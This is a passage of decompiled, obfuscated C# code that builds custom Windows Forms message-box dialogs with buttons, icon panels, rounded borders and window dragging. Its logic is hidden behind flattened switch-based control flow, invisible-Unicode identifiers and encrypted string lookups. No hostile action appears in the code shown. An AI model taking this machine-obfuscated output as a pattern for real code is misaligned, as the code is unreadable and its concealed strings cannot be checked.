		int num8 = default;
		Panel panel2 = default;
		string text = default;
		Button button2 = default;
		Size size2 = default;
		int num12 = default;
		Panel panel = default;
		string text2 = default;
		bool _uj;
		MouseEventHandler value3 = default;
		MouseEventHandler value = default;
		Point _Df = default;
		MouseEventHandler value2 = default;
		while (true)
		{
			int num = -1206535361;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -513782667)) % 5)
				{
				case 4u:
					break;
				case 0u:
					P_4 = _pl._zA(P_4);
					num = (int)((num2 * 1548546524) ^ 0x5B94E905);
					continue;
				case 1u:
					P_2 = _pl._zA(P_2);
					P_3 = _pl._zA(P_3);
					num = ((int)num2 * -2053986343) ^ 0x2D53D80A;
					continue;
				case 2u:
					_Fh = P_1;
					num = (int)(num2 * 1521390600) ^ -1015429621;
					continue;
				default:
				{
					if (_Ak != null)
					{
						try
						{
							result = _Ak(_Fh, P_2, P_3, P_4, P_5, P_6, P_7);
							return result;
						}
						catch
						{
						}
					}
					ref Color reference = ref _qh;
					Color color;
					if (_Fh != 0)
					{
						if (_Fh == 1)
						{
							color = _3c;
						}
						else
						{
							color = ((_Fh == 5) ? _Di : _Kf);
						}
					}
					else
					{
						color = _oi;
					}
					reference = color;
					int num3 = 504;
					while (true)
					{
						int num4 = -365877279;
						while (true)
						{
							string text3;
							switch ((num2 = (uint)(num4 ^ -513782667)) % 71)
							{
							case 47u:
								break;
							case 22u:
								x = 72;
								num9 = num15 - 46;
								num4 = (int)((num2 * 269531859) ^ 0x2DE2842C);
								continue;
							case 60u:
								label.ForeColor = _7d;
								num4 = ((int)num2 * -1627651538) ^ 0x1B546ECF;
								continue;
							case 4u:
							{
								int num11;
								if (num10 >= array.Length)
								{
									num4 = -905641284;
									num11 = num4;
								}
								else
								{
									num4 = -1976935575;
									num11 = num4;
								}
								continue;
							}
							case 53u:
								label2.Size = new Size(num9, size.Height + 8);
								_cI.Controls.Add(label2);
								num4 = ((int)num2 * -2052281673) ^ -442835591;
								continue;
							case 50u:
								num4 = (int)((num2 * 498672711) ^ 0x6690AE36);
								continue;
							case 30u:
								label3.Text = P_4;
								num4 = (int)(num2 * 1684746715) ^ -439699405;
								continue;
							case 42u:
							{
								int num27;
								int num28;
								if (P_4 == null)
								{
									num27 = -1925948153;
									num28 = num27;
								}
								else
								{
									num27 = -862587183;
									num28 = num27;
								}
								num4 = num27 ^ ((int)num2 * -1624889000);
								continue;
							}
							case 7u:
							{
								int num24;
								if (P_7 != null)
								{
									num4 = -1351538327;
									num24 = num4;
								}
								else
								{
									num4 = -1414224569;
									num24 = num4;
								}
								continue;
							}
							case 40u:
								button = _1f(P_6, num3 - num16 - num17 - 10 - num20, num5, num20, num6, 2);
								num4 = ((int)num2 * -203085163) ^ -139347748;
								continue;
							case 58u:
								_cI.Text = P_2;
								num4 = (int)(num2 * 1034454148) ^ -993102166;
								continue;
							case 36u:
								label.Text = P_2;
								num4 = ((int)num2 * -1315680126) ^ -1181361997;
								continue;
							case 55u:
								panel3.Location = new Point(num16, 24);
								num4 = ((int)num2 * -1371239591) ^ -1620460624;
								continue;
							case 25u:
								font3 = new Font(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2001397862), 13f, FontStyle.Bold);
								font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 10f);
								num4 = -513497111;
								continue;
							case 64u:
								label3.BackColor = Color.Transparent;
								num4 = ((int)num2 * -575183658) ^ 0x72067F29;
								continue;
							case 19u:
								label3.Location = new Point(15, 10);
								num4 = (int)(num2 * 1273195568) ^ -2082878016;
								continue;
							case 5u:
								label2.ForeColor = _K;
								num4 = (int)(num2 * 1207110399) ^ -1836044323;
								continue;
							case 66u:
								panel3.Paint += [MethodImpl(MethodImplOptions.NoInlining)] (object obj3, PaintEventArgs e) =>
								{
									e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
									GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, 33, 33), 10);
									try
									{
										SolidBrush solidBrush = new SolidBrush(_qh);
										try
										{
											e.Graphics.FillPath(solidBrush, graphicsPath);
										}
										finally
										{
											if (solidBrush != null)
											{
												while (true)
												{
													IL_003d:
													int num29 = -691551329;
													while (true)
													{
														uint num30;
														switch ((num30 = (uint)(num29 ^ -1534076207)) % 3)
														{
														case 2u:
															break;
														default:
															goto end_IL_0042;
														case 1u:
															goto IL_0060;
														case 0u:
															goto end_IL_0042;
														}
														goto IL_003d;
														IL_0060:
														((IDisposable)solidBrush).Dispose();
														num29 = (int)((num30 * 1510854494) ^ 0x5EC9D31);
														continue;
														end_IL_0042:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (graphicsPath != null)
										{
											while (true)
											{
												IL_007c:
												int num31 = -1773222766;
												while (true)
												{
													uint num30;
													switch ((num30 = (uint)(num31 ^ -1534076207)) % 3)
													{
													case 2u:
														break;
													default:
														goto end_IL_0081;
													case 1u:
														goto IL_009f;
													case 0u:
														goto end_IL_0081;
													}
													goto IL_007c;
													IL_009f:
													((IDisposable)graphicsPath).Dispose();
													num31 = ((int)num30 * -1289182602) ^ -1773951996;
													continue;
													end_IL_0081:
													break;
												}
												break;
											}
										}
									}
									string text4;
									if (_Fh != 0)
									{
										while (true)
										{
											int num32 = -1827762293;
											while (true)
											{
												uint num30;
												switch ((num30 = (uint)(num32 ^ -1534076207)) % 5)
												{
												case 0u:
													break;
												case 4u:
													goto IL_00ec;
												case 2u:
													goto IL_0105;
												case 3u:
													goto IL_011e;
												default:
													goto IL_0137;
												}
												break;
												IL_011e:
												if (_Fh != 2)
												{
													num32 = (int)(num30 * 1445086892) ^ -1298548054;
													continue;
												}
												goto IL_0145;
												IL_00ec:
												if (_Fh != 1)
												{
													num32 = ((int)num30 * -422863534) ^ 0x321B2FCB;
													continue;
												}
												goto IL_0161;
												IL_0105:
												if (_Fh != 5)
												{
													num32 = (int)((num30 * 294374474) ^ 0xE30D25);
													continue;
												}
												goto IL_0153;
											}
											continue;
											IL_0161:
											text4 = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1300501390);
											break;
											IL_0137:
											text4 = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1375720638);
											break;
											IL_0145:
											text4 = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1353244724);
											break;
											IL_0153:
											text4 = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1002036952);
											break;
										}
									}
									else
									{
										text4 = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(628027026);
									}
									string s = text4;
									Font font4 = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 15f, FontStyle.Bold);
									try
									{
										SolidBrush solidBrush2 = new SolidBrush(_yG(_qh));
										try
										{
											StringFormat format = new StringFormat
											{
												Alignment = StringAlignment.Center,
												LineAlignment = StringAlignment.Center
											};
											e.Graphics.DrawString(s, font4, solidBrush2, new RectangleF(0f, 0f, 34f, 34f), format);
										}
										finally
										{
											if (solidBrush2 != null)
											{
												while (true)
												{
													IL_01ed:
													int num33 = -890139013;
													while (true)
													{
														uint num30;
														switch ((num30 = (uint)(num33 ^ -1534076207)) % 3)
														{
														case 0u:
															break;
														default:
															goto end_IL_01f2;
														case 1u:
															goto IL_0210;
														case 2u:
															goto end_IL_01f2;
														}
														goto IL_01ed;
														IL_0210:
														((IDisposable)solidBrush2).Dispose();
														num33 = ((int)num30 * -1590360276) ^ 0x5BA865DB;
														continue;
														end_IL_01f2:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (font4 != null)
										{
											while (true)
											{
												IL_022d:
												int num34 = -647722313;
												while (true)
												{
													uint num30;
													switch ((num30 = (uint)(num34 ^ -1534076207)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_0232;
													case 2u:
														goto IL_0250;
													case 1u:
														goto end_IL_0232;
													}
													goto IL_022d;
													IL_0250:
													((IDisposable)font4).Dispose();
													num34 = ((int)num30 * -896278274) ^ -1816625441;
													continue;
													end_IL_0232:
													break;
												}
												break;
											}
										}
									}
								};
								num4 = ((int)num2 * -116254518) ^ 0x59704928;
								continue;
							case 52u:
								font2 = new Font(_ab.FontFamily, 13f, FontStyle.Bold);
								num4 = ((int)num2 * -623672406) ^ -1930412911;
								continue;
							case 38u:
								label2.Text = P_3;
								label2.Font = font;
								num4 = ((int)num2 * -458090152) ^ 0x109212B2;
								continue;
							case 14u:
								_cI.Controls.Add(label);
								num8 = 0;
								num4 = ((int)num2 * -1766798252) ^ -1960046890;
								continue;
							case 8u:
								_cI.Width = num3;
								num4 = ((int)num2 * -1168272738) ^ -671047718;
								continue;
							case 6u:
							{
								Button button3 = _1f(P_7, num3 - num16 - num17 - 10 - 112 - 10 - 118, num5, 118, num6, 2);
								button3.DialogResult = DialogResult.No;
								_cI.Controls.Add(button3);
								num4 = (int)(num2 * 1549249749) ^ -264938079;
								continue;
							}
							case 54u:
								array = P_3.Split('\n');
								num4 = (int)((num2 * 1927344054) ^ 0x47D2B8BB);
								continue;
							case 49u:
								_cI = new _LK();
								num4 = (int)(num2 * 1897306624) ^ -683257688;
								continue;
							case 10u:
								panel2.BackColor = _Di;
								num4 = ((int)num2 * -1974497971) ^ 0x769F1330;
								continue;
							case 21u:
								num16 = 26;
								num4 = ((int)num2 * -1083830253) ^ -1148898906;
								continue;
							case 2u:
								num8 += TextRenderer.MeasureText((text.Length == 0) ? _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1967360181) : text, font, new Size(num9, 0), TextFormatFlags.WordBreak).Height;
								num4 = -1669911338;
								continue;
							case 18u:
								num5 = 58 + size.Height + 22;
								num4 = ((int)num2 * -823794626) ^ -913010971;
								continue;
							case 46u:
							{
								int num25;
								int num26;
								if (P_4.Length > 0)
								{
									num25 = -1773547313;
									num26 = num25;
								}
								else
								{
									num25 = -402969037;
									num26 = num25;
								}
								num4 = num25 ^ (int)(num2 * 704024613);
								continue;
							}
							case 69u:
								button2.TabStop = false;
								num4 = (int)((num2 * 763917968) ^ 0x6C3165C4);
								continue;
							case 9u:
								label3.Size = new Size(num9 - 30, size2.Height + 2);
								num4 = (int)(num2 * 1465755953) ^ -55155776;
								continue;
							case 11u:
								_cI.ShowInTaskbar = false;
								_cI.BackColor = _jI;
								_cI.Font = font;
								num4 = ((int)num2 * -1977458661) ^ -1254876302;
								continue;
							case 35u:
								num5 += 6;
								num4 = -705041510;
								continue;
							case 24u:
								label.Font = font3;
								num4 = (int)(num2 * 833248048) ^ -1778778546;
								continue;
							case 26u:
								size2 = TextRenderer.MeasureText(P_4, font2, new Size(num9 - 30, 0), TextFormatFlags.WordBreak);
								num12 = size2.Height + 22;
								panel = new Panel();
								panel.Location = new Point(x, num5);
								panel.Size = new Size(num9, num12);
								num4 = -1255536269;
								continue;
							case 32u:
								num6 = 36;
								if (P_5 != null)
								{
									num4 = -323201200;
									continue;
								}
								text3 = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1396413535);
								goto IL_08fd;
							case 1u:
								_cI.Controls.Add(button);
								num4 = ((int)num2 * -525200185) ^ -2063470512;
								continue;
							case 31u:
								_cI.Controls.Add(panel3);
								label = new Label();
								num4 = ((int)num2 * -650318345) ^ 0x5364DDAA;
								continue;
							case 65u:
								panel3.Size = new Size(34, 34);
								panel3.BackColor = Color.Transparent;
								num4 = ((int)num2 * -1811608519) ^ 0x1591656E;
								continue;
							case 43u:
							{
								font2 = _3E;
								int num23;
								if (P_4.IndexOf(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(751539347)) >= 0)
								{
									num4 = -122363344;
									num23 = num4;
								}
								else
								{
									num4 = -306695101;
									num23 = num4;
								}
								continue;
							}
							case 28u:
								num10 = 0;
								num4 = ((int)num2 * -1162484061) ^ -1829219942;
								continue;
							case 68u:
								num5 += num12 + 24;
								num4 = (int)((num2 * 372617365) ^ 0x5D30299B);
								continue;
							case 12u:
								panel2.Size = new Size(3, num12);
								num4 = ((int)num2 * -1565726874) ^ 0x10B106E2;
								continue;
							case 33u:
								size = new Size(num9, num8);
								label2 = new Label();
								num4 = (int)((num2 * 1267704721) ^ 0x50D8110D);
								continue;
							case 20u:
								label3.ForeColor = _Di;
								num4 = (int)(num2 * 180182101) ^ -1713054606;
								continue;
							case 67u:
								label2.BackColor = Color.Transparent;
								num4 = ((int)num2 * -745836475) ^ 0x20EB7FF;
								continue;
							case 56u:
								text3 = P_5;
								goto IL_08fd;
							case 70u:
								label3.Font = font2;
								num4 = ((int)num2 * -838213917) ^ -1167973568;
								continue;
							case 0u:
							{
								int num21;
								int num22;
								if (P_7.Length <= 0)
								{
									num21 = 370426559;
									num22 = num21;
								}
								else
								{
									num21 = 835107779;
									num22 = num21;
								}
								num4 = num21 ^ (int)(num2 * 948958482);
								continue;
							}
							case 45u:
								_cI.KeyPreview = true;
								num4 = ((int)num2 * -14577081) ^ 0x497E1B72;
								continue;
							case 23u:
								panel2.Location = new Point(0, 0);
								num4 = (int)(num2 * 1812678032) ^ -541611899;
								continue;
							case 59u:
								button2.DialogResult = DialogResult.OK;
								num4 = ((int)num2 * -609115542) ^ -1933088559;
								continue;
							case 44u:
								panel.BackColor = _sk(_jI, _Di, 0.12);
								num4 = ((int)num2 * -692809528) ^ -1281041525;
								continue;
							case 29u:
								panel.Controls.Add(panel2);
								label3 = new Label();
								num4 = ((int)num2 * -417547919) ^ 0x1D1EE3C0;
								continue;
							case 48u:
								num20 = Math.Max(112, TextRenderer.MeasureText(P_6, font).Width + 30);
								num4 = ((int)num2 * -499801104) ^ -553347540;
								continue;
							case 17u:
							{
								int num18;
								int num19;
								if (P_6.Length <= 0)
								{
									num18 = -2082133712;
									num19 = num18;
								}
								else
								{
									num18 = -1391756912;
									num19 = num18;
								}
								num4 = num18 ^ (int)(num2 * 1994537004);
								continue;
							}
							case 3u:
								num15 = num3 - num16 * 2;
								num4 = ((int)num2 * -1217934040) ^ -1100247939;
								continue;
							case 63u:
								_cI.FormBorderStyle = FormBorderStyle.None;
								_cI.StartPosition = ((!(P_0 is Form) || !((Form)P_0).Visible) ? FormStartPosition.CenterScreen : FormStartPosition.CenterParent);
								num4 = -1520024267;
								continue;
							case 37u:
								num10++;
								num4 = (int)((num2 * 777200726) ^ 0x63F4F039);
								continue;
							case 57u:
								num4 = (int)((num2 * 608951152) ^ 0x3A169D3A);
								continue;
							case 62u:
								panel.Controls.Add(label3);
								_cI.Controls.Add(panel);
								num4 = ((int)num2 * -1176143811) ^ 0x7F703ED;
								continue;
							case 41u:
								num17 = Math.Max(120, TextRenderer.MeasureText(text2, font).Width + 30);
								button2 = _1f(text2, num3 - num16 - num17, num5, num17, num6, (_Fh == 2) ? 2 : ((_Fh == 1) ? 3 : 0));
								num4 = -856110033;
								continue;
							case 61u:
								text = array[num10];
								num4 = -738126990;
								continue;
							case 15u:
							{
								_cI.Controls.Add(button2);
								int num13;
								int num14;
								if (P_6 != null)
								{
									num13 = 416090827;
									num14 = num13;
								}
								else
								{
									num13 = 1324895180;
									num14 = num13;
								}
								num4 = num13 ^ ((int)num2 * -120520882);
								continue;
							}
							case 13u:
								panel3 = new Panel();
								num4 = (int)((num2 * 622200355) ^ 0x65E1EF01);
								continue;
							case 34u:
								panel.Region = new Region(_Nd(new Rectangle(0, 0, num9, num12), 8));
								panel2 = new Panel();
								num4 = ((int)num2 * -868913216) ^ -2124851236;
								continue;
							case 51u:
								label2.Location = new Point(x, 58);
								num4 = (int)(num2 * 1397238430) ^ -1930127451;
								continue;
							case 39u:
								button.DialogResult = DialogResult.Cancel;
								num4 = (int)(num2 * 1107448043) ^ -1303987487;
								continue;
							case 27u:
								label.BackColor = Color.Transparent;
								label.Location = new Point(x, 22);
								label.Size = new Size(num9, 30);
								num4 = (int)((num2 * 1585866527) ^ 0xEE5AFB1);
								continue;
							default:
								{
									_cI.Height = num5 + num6 + 26;
									try
									{
										_cI.Region = new Region(_Nd(new Rectangle(0, 0, _cI.Width, _cI.Height), 12));
									}
									catch
									{
									}
									_cI.Paint += (object obj3, PaintEventArgs e) =>
									{
										e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
										GraphicsPath graphicsPath = default;
										Region clip = default;
										while (true)
										{
											int num29 = 1276707304;
											while (true)
											{
												uint num30;
												switch ((num30 = (uint)(num29 ^ 0x71EE958E)) % 5)
												{
												case 2u:
													break;
												case 3u:
													graphicsPath = _Nd(new Rectangle(0, 0, _cI.Width - 1, _cI.Height - 1), 12);
													num29 = (int)(num30 * 396026921) ^ -619856152;
													continue;
												case 0u:
													clip = e.Graphics.Clip;
													num29 = ((int)num30 * -769613556) ^ -714241557;
													continue;
												case 1u:
													e.Graphics.SetClip(graphicsPath, CombineMode.Intersect);
													num29 = (int)(num30 * 913097829) ^ -2045979869;
													continue;
												default:
												{
													SolidBrush solidBrush = new SolidBrush(_qh);
													try
													{
														e.Graphics.FillRectangle(solidBrush, 0, 0, _cI.Width, 4);
													}
													finally
													{
														if (solidBrush != null)
														{
															while (true)
															{
																IL_00d7:
																int num31 = 2002154464;
																while (true)
																{
																	switch ((num30 = (uint)(num31 ^ 0x71EE958E)) % 3)
																	{
																	case 0u:
																		break;
																	default:
																		goto end_IL_00dc;
																	case 2u:
																		goto IL_00fa;
																	case 1u:
																		goto end_IL_00dc;
																	}
																	goto IL_00d7;
																	IL_00fa:
																	((IDisposable)solidBrush).Dispose();
																	num31 = (int)(num30 * 1995716843) ^ -1913420475;
																	continue;
																	end_IL_00dc:
																	break;
																}
																break;
															}
														}
													}
													e.Graphics.Clip = clip;
													Pen pen = new Pen(_Kj, 1f);
													try
													{
														e.Graphics.DrawPath(pen, graphicsPath);
													}
													finally
													{
														if (pen != null)
														{
															while (true)
															{
																IL_013f:
																int num32 = 596182531;
																while (true)
																{
																	switch ((num30 = (uint)(num32 ^ 0x71EE958E)) % 3)
																	{
																	case 0u:
																		break;
																	default:
																		goto end_IL_0144;
																	case 2u:
																		goto IL_0162;
																	case 1u:
																		goto end_IL_0144;
																	}
																	goto IL_013f;
																	IL_0162:
																	((IDisposable)pen).Dispose();
																	num32 = ((int)num30 * -1237260413) ^ -1050093352;
																	continue;
																	end_IL_0144:
																	break;
																}
																break;
															}
														}
													}
													graphicsPath.Dispose();
													return;
												}
												}
												break;
											}
										}
									};
									_cI.KeyDown += (object obj3, KeyEventArgs e) =>
									{
										if (e.KeyCode == Keys.Escape)
										{
											while (true)
											{
												int num29 = -1008244403;
												while (true)
												{
													uint num30;
													switch ((num30 = (uint)(num29 ^ -1889003473)) % 3)
													{
													case 2u:
														break;
													default:
														return;
													case 1u:
														goto IL_002c;
													case 0u:
														return;
													}
													break;
													IL_002c:
													_cI.DialogResult = DialogResult.Cancel;
													_cI.Close();
													num29 = (int)((num30 * 2142730855) ^ 0xEFAC32);
												}
											}
										}
									};
									_uj = false;
									while (true)
									{
										int num7 = -1704212072;
										while (true)
										{
											switch ((num2 = (uint)(num7 ^ -513782667)) % 11)
											{
											case 6u:
												break;
											case 2u:
												_cI.MouseDown += value3;
												_cI.MouseMove += value;
												num7 = ((int)num2 * -675013115) ^ 0x17E979AC;
												continue;
											case 7u:
												label2.MouseMove += value;
												num7 = (int)(num2 * 423073248) ^ -1349455937;
												continue;
											case 4u:
												value3 = (object obj3, MouseEventArgs e) =>
												{
													if (e.Button == MouseButtons.Left)
													{
														while (true)
														{
															int num29 = -744468718;
															while (true)
															{
																uint num30;
																switch ((num30 = (uint)(num29 ^ -1662062763)) % 3)
																{
																case 0u:
																	break;
																default:
																	return;
																case 1u:
																	goto IL_002f;
																case 2u:
																	return;
																}
																break;
																IL_002f:
																_uj = true;
																_Df = Control.MousePosition;
																num29 = (int)(num30 * 185040765) ^ -535538525;
															}
														}
													}
												};
												value = delegate
												{
													Point mousePosition = default;
													if (_uj)
													{
														while (true)
														{
															int num29 = 178329147;
															while (true)
															{
																uint num30;
																switch ((num30 = (uint)(num29 ^ 0x76816702)) % 5)
																{
																case 4u:
																	break;
																default:
																	return;
																case 1u:
																	mousePosition = Control.MousePosition;
																	num29 = (int)((num30 * 687167593) ^ 0x3B166992);
																	continue;
																case 2u:
																	_cI.Left += mousePosition.X - _Df.X;
																	num29 = ((int)num30 * -1567574782) ^ 0x41483C55;
																	continue;
																case 3u:
																	_cI.Top += mousePosition.Y - _Df.Y;
																	_Df = mousePosition;
																	num29 = ((int)num30 * -476635297) ^ 0x1EC78C02;
																	continue;
																case 0u:
																	return;
																}
																break;
															}
														}
													}
												};
												num7 = (int)(num2 * 723498429) ^ -942194662;
												continue;
											case 8u:
												_Df = Point.Empty;
												num7 = ((int)num2 * -1061048721) ^ 0x605B6218;
												continue;
											case 9u:
												_cI.MouseUp += value2;
												label.MouseDown += value3;
												num7 = ((int)num2 * -1275581468) ^ 0x564B4006;
												continue;
											case 10u:
												label2.MouseDown += value3;
												num7 = ((int)num2 * -482030407) ^ 0x462D2C6E;
												continue;
											case 0u:
												label2.MouseUp += value2;
												return _cI.ShowDialog(P_0);
											case 1u:
												value2 = delegate
												{
													_uj = false;
												};
												num7 = ((int)num2 * -1772630012) ^ 0x5582EF25;
												continue;
											case 5u:
												label.MouseMove += value;
												label.MouseUp += value2;
												num7 = ((int)num2 * -1254350712) ^ -1365071303;
												continue;
											default:
												return result;
											}
											break;
										}
									}
								}
								IL_08fd:
								text2 = text3;
								num4 = -673249653;
								continue;
							}
							break;
						}
					}
				}
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static int _Ue(IWin32Window P_0, string P_1, string P_2, string[] P_3, string P_4)
	{
		Form _2E = default;
		int num16 = default;
		int num3 = default;
		int num4 = default;
		int num17 = default;
		int num14 = default;
		int width = default;
		Button button3 = default;
		Button button2 = default;
		Font font2 = default;
		Label label = default;
		int height = default;
		Font font = default;
		Size size = default;
		Label label2 = default;
		Button button = default;
		int num15 = default;
		bool _sd = default;
		MouseEventHandler value2 = default;
		MouseEventHandler value3 = default;
		MouseEventHandler value = default;
		DialogResult dialogResult = default;
		Point _0C = default;
		while (true)
		{
			int num = 1371863547;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x11668180)) % 43)
				{
				case 34u:
					break;
				case 38u:
					_2E.StartPosition = FormStartPosition.CenterParent;
					_2E.ShowInTaskbar = false;
					_2E.BackColor = _qD;
					num = ((int)num2 * -519958556) ^ 0x4A0BBA0B;
					continue;
				case 15u:
				{
					Button button4 = _1f(P_3[2], num16 + 106, num3, 120, num4, 2);
					button4.DialogResult = DialogResult.Yes;
					_2E.Controls.Add(button4);
					num = ((int)num2 * -504075345) ^ -281559004;
					continue;
				}
				case 16u:
					num17 = 640;
					num14 = 26;
					width = num17 - num14 * 2;
					num = ((int)num2 * -883000162) ^ 0x7A4F8CD1;
					continue;
				case 18u:
					button3.DialogResult = DialogResult.Cancel;
					num = ((int)num2 * -1017827166) ^ 0x5E49435D;
					continue;
				case 4u:
					button2 = _1f(P_3[0], num16 + 386, num3, 120, num4, 2);
					button2.DialogResult = DialogResult.OK;
					num = ((int)num2 * -741077505) ^ 0x3E52A265;
					continue;
				case 9u:
					font2 = new Font(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2001397862), 10f);
					num = 1001151486;
					continue;
				case 21u:
					label.Size = new Size(width, height + 8);
					_2E.Controls.Add(label);
					num = (int)((num2 * 68206662) ^ 0x5A4C2AC7);
					continue;
				case 2u:
					font = new Font(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2001397862), 12.5f, FontStyle.Bold);
					num = 243835972;
					continue;
				case 35u:
					num3 = 58 + height + 26;
					num4 = 38;
					num = ((int)num2 * -499205426) ^ -930062213;
					continue;
				case 39u:
					button3 = _1f(P_4, num16, num3, 96, num4, 2);
					num = (int)(num2 * 909830063) ^ -1792223099;
					continue;
				case 33u:
					_2E = new _LK();
					num = ((int)num2 * -1970324969) ^ -926576362;
					continue;
				case 20u:
				{
					int num27;
					if (P_3 != null)
					{
						num = 131627764;
						num27 = num;
					}
					else
					{
						num = 377073985;
						num27 = num;
					}
					continue;
				}
				case 32u:
					size = TextRenderer.MeasureText(P_2, font2, new Size(width, 0), TextFormatFlags.WordBreak);
					num = ((int)num2 * -590076618) ^ 0x8E6E298;
					continue;
				case 26u:
				{
					int num21;
					int num22;
					if (P_3.Length > 1)
					{
						num21 = 1893319951;
						num22 = num21;
					}
					else
					{
						num21 = 1111251757;
						num22 = num21;
					}
					num = num21 ^ ((int)num2 * -1097565225);
					continue;
				}
				case 28u:
					label2.Size = new Size(width, 30);
					num = (int)((num2 * 1751632377) ^ 0x707DCA92);
					continue;
				case 30u:
					label2.ForeColor = _7d;
					label2.BackColor = Color.Transparent;
					label2.Location = new Point(num14, 20);
					num = ((int)num2 * -676962855) ^ -1496730422;
					continue;
				case 5u:
					_2E.Controls.Add(button2);
					num = (int)(num2 * 1145983951) ^ -1522923143;
					continue;
				case 7u:
					button.DialogResult = DialogResult.No;
					_2E.Controls.Add(button);
					num = ((int)num2 * -85254131) ^ -749499183;
					continue;
				case 10u:
				{
					int num10;
					int num11;
					if (P_3[2] == null)
					{
						num10 = 1867768844;
						num11 = num10;
					}
					else
					{
						num10 = 993846196;
						num11 = num10;
					}
					num = num10 ^ ((int)num2 * -1761173298);
					continue;
				}
				case 25u:
				{
					int num28;
					int num29;
					if (P_3[1] == null)
					{
						num28 = -1000823468;
						num29 = num28;
					}
					else
					{
						num28 = -1973796275;
						num29 = num28;
					}
					num = num28 ^ (int)(num2 * 1682270887);
					continue;
				}
				case 3u:
					_2E.Font = font2;
					num = (int)((num2 * 1324293036) ^ 0x3762A1FC);
					continue;
				case 40u:
				{
					int num25;
					int num26;
					if (P_3.Length <= 2)
					{
						num25 = 1404505556;
						num26 = num25;
					}
					else
					{
						num25 = 623773949;
						num26 = num25;
					}
					num = num25 ^ ((int)num2 * -1628941867);
					continue;
				}
				case 8u:
				{
					int num23;
					int num24;
					if (P_3[0] != null)
					{
						num23 = 232579384;
						num24 = num23;
					}
					else
					{
						num23 = 558499754;
						num24 = num23;
					}
					num = num23 ^ ((int)num2 * -837165337);
					continue;
				}
				case 22u:
					label.Text = P_2;
					num = ((int)num2 * -395201204) ^ -268420215;
					continue;
				case 6u:
					button = _1f(P_3[1], num16 + 236, num3, 140, num4, 2);
					num = ((int)num2 * -710344896) ^ 0x5FA1A050;
					continue;
				case 31u:
					_2E.FormBorderStyle = FormBorderStyle.None;
					num = ((int)num2 * -556453144) ^ 0x62F8D249;
					continue;
				case 14u:
					label.Font = font2;
					label.ForeColor = _K;
					num = (int)((num2 * 719850368) ^ 0x3424686C);
					continue;
				case 19u:
					P_1 = _pl._zA(P_1);
					num = (int)((num2 * 1073053698) ^ 0x7AE9DCF);
					continue;
				case 23u:
					_2E.Text = P_1;
					_2E.Width = num17;
					num = (int)((num2 * 720920093) ^ 0x1FF37BD3);
					continue;
				case 13u:
				{
					_2E.Controls.Add(button3);
					int num19;
					int num20;
					if (P_3 != null)
					{
						num19 = -308422547;
						num20 = num19;
					}
					else
					{
